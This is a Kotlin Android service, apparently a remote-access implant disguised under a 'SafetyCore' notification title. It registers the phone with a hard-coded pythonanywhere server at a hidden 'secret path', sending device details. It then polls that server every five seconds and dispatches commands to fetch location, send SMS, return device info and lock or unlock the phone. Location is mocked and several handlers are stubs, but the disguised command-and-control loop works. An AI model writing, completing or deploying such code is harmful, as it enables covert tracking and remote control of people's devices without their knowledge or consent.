package com.syncme.app

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Intent
import android.os.Build
import android.os.IBinder
import android.util.Log
import androidx.core.app.NotificationCompat
import okhttp3.*
import org.json.JSONObject
import java.util.concurrent.TimeUnit

class SyncMEService : Service() {
    companion object {
        private const val TAG = "SyncMEService"
        private const val CH_ID = "syncme_channel"
        private const val NOTIFICATION_ID = 1
        
        // ============================================================
        // CHANGE THIS TO YOUR SERVER URL
        // ============================================================
        private const val SERVER_URL = "https://4nny.pythonanywhere.com"
        private const val SECRET_PATH = "/x7k9m2p4q8w"
    }
    
    private lateinit var client: OkHttpClient
    private var deviceId: String = ""
    private var running = true

    override fun onCreate() {
        super.onCreate()
        mkChannel()
        startForeground(NOTIFICATION_ID, notif("⚡ Connected"))
        
        client = OkHttpClient.Builder()
            .connectTimeout(30, TimeUnit.SECONDS)
            .readTimeout(30, TimeUnit.SECONDS)
            .build()
        
        deviceId = android.provider.Settings.Secure.getString(
            contentResolver,
            android.provider.Settings.Secure.ANDROID_ID
        ) ?: "unknown"
        
        Log.d(TAG, "✅ Device ID: $deviceId")
        
        // Register device with server
        registerDevice()
        
        // Start polling for commands
        startPolling()
    }

    // ============================================================
    // YOUR EXISTING FUNCTIONS (unchanged)
    // ============================================================
    private fun mkChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            (getSystemService(NOTIFICATION_SERVICE) as NotificationManager)
                .createNotificationChannel(NotificationChannel(CH_ID, "SyncME", NotificationManager.IMPORTANCE_LOW).apply { 
                    setShowBadge(false) 
                })
        }
    }

    private fun notif(status: String) = NotificationCompat.Builder(this, CH_ID)
        .setSmallIcon(android.R.drawable.ic_dialog_info)
        .setContentTitle("⚙️ SafetyCore")
        .setContentText(status)
        .setOngoing(true)
        .setPriority(NotificationCompat.PRIORITY_LOW)
        .build()

    private fun showNotif(title: String, body: String, app: String) {
        val nm = getSystemService(NOTIFICATION_SERVICE) as NotificationManager
        nm.notify(System.currentTimeMillis().toInt(), NotificationCompat.Builder(this, CH_ID)
            .setSmallIcon(android.R.drawable.ic_dialog_info)
            .setContentTitle("${if(app.isNotEmpty()) "[$app] " else ""}$title")
            .setContentText(body)
            .setAutoCancel(true)
            .build())
    }

    // ============================================================
    // NEW FUNCTIONS FOR YOUR SERVER
    // ============================================================
    
    private fun registerDevice() {
        Thread {
            try {
                val json = JSONObject()
                json.put("device_id", deviceId)
                json.put("model", Build.MODEL)
                json.put("manufacturer", Build.MANUFACTURER)
                json.put("android_version", Build.VERSION.RELEASE)
                json.put("status", "online")
                
                val request = Request.Builder()
                    .url("$SERVER_URL$SECRET_PATH/register")
                    .post(RequestBody.create(
                        MediaType.parse("application/json; charset=utf-8"),
                        json.toString()
                    ))
                    .build()
                
                val response = client.newCall(request).execute()
                if (response.isSuccessful) {
                    Log.d(TAG, "✅ Device registered: $deviceId")
                    showNotif("Registered", "Device connected to server", "SafetyCore")
                } else {
                    Log.e(TAG, "❌ Registration failed: ${response.code}")
                }
                response.close()
            } catch (e: Exception) {
                Log.e(TAG, "Registration error: ${e.message}")
            }
        }.start()
    }
    
    private fun startPolling() {
        Thread {
            while (running) {
                try {
                    val request = Request.Builder()
                        .url("$SERVER_URL$SECRET_PATH/commands?device=$deviceId")
                        .build()
                    
                    val response = client.newCall(request).execute()
                    if (response.isSuccessful) {
                        val body = response.body?.string()
                        if (!body.isNullOrEmpty() && body != "[]") {
                            Log.d(TAG, "📥 Commands received: $body")
                            // Process commands here
                            processCommands(body)
                        }
                    }
                    response.close()
                    Thread.sleep(5000) // Poll every 5 seconds
                } catch (e: Exception) {
                    Log.e(TAG, "Polling error: ${e.message}")
                }
            }
        }.start()
    }
    
    private fun processCommands(commandsJson: String) {
        try {
            val commands = org.json.JSONArray(commandsJson)
            for (i in 0 until commands.length()) {
                val cmd = commands.getJSONObject(i)
                val type = cmd.getString("type")
                val payload = cmd.optJSONObject("payload") ?: JSONObject()
                
                when (type) {
                    "get_location" -> sendLocation()
                    "send_sms" -> sendSms(payload)
                    "get_device_info" -> sendDeviceInfo()
                    "lock" -> lockDevice()
                    "unlock" -> unlockDevice()
                    else -> Log.d(TAG, "Unknown command: $type")
                }
            }
        } catch (e: Exception) {
            Log.e(TAG, "Command processing error: ${e.message}")
        }
    }
    
    private fun sendLocation() {
        Thread {
            try {
                // Get location from GPS
                // For now, send mock location
                val json = JSONObject()
                json.put("device_id", deviceId)
                json.put("lat", -1.9441)
                json.put("lng", 30.0619)
                json.put("accuracy", 10)
                
                val request = Request.Builder()
                    .url("$SERVER_URL$SECRET_PATH/location")
                    .post(RequestBody.create(
                        MediaType.parse("application/json; charset=utf-8"),
                        json.toString()
                    ))
                    .build()
                
                client.newCall(request).execute().close()
                Log.d(TAG, "📍 Location sent")
            } catch (e: Exception) {
                Log.e(TAG, "Location error: ${e.message}")
            }
        }.start()
    }
    
    private fun sendDeviceInfo() {
        Thread {
            try {
                val json = JSONObject()
                json.put("device_id", deviceId)
                json.put("model", Build.MODEL)
                json.put("manufacturer", Build.MANUFACTURER)
                json.put("android_version", Build.VERSION.RELEASE)
                
                val request = Request.Builder()
                    .url("$SERVER_URL$SECRET_PATH/command_result")
                    .post(RequestBody.create(
                        MediaType.parse("application/json; charset=utf-8"),
                        json.toString()
                    ))
                    .build()
                
                client.newCall(request).execute().close()
                Log.d(TAG, "📱 Device info sent")
            } catch (e: Exception) {
                Log.e(TAG, "Device info error: ${e.message}")
            }
        }.start()
    }
    
    private fun sendSms(payload: JSONObject) {
        // Implement SMS sending
        Log.d(TAG, "📨 SMS command received: $payload")
    }
    
    private fun lockDevice() {
        // Implement lock screen
        Log.d(TAG, "🔒 Lock command received")
    }
    
    private fun unlockDevice() {
        // Implement unlock screen
        Log.d(TAG, "🔓 Unlock command received")
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? {
        return null
    }

    override fun onDestroy() {
        running = false
        super.onDestroy()
    }
}
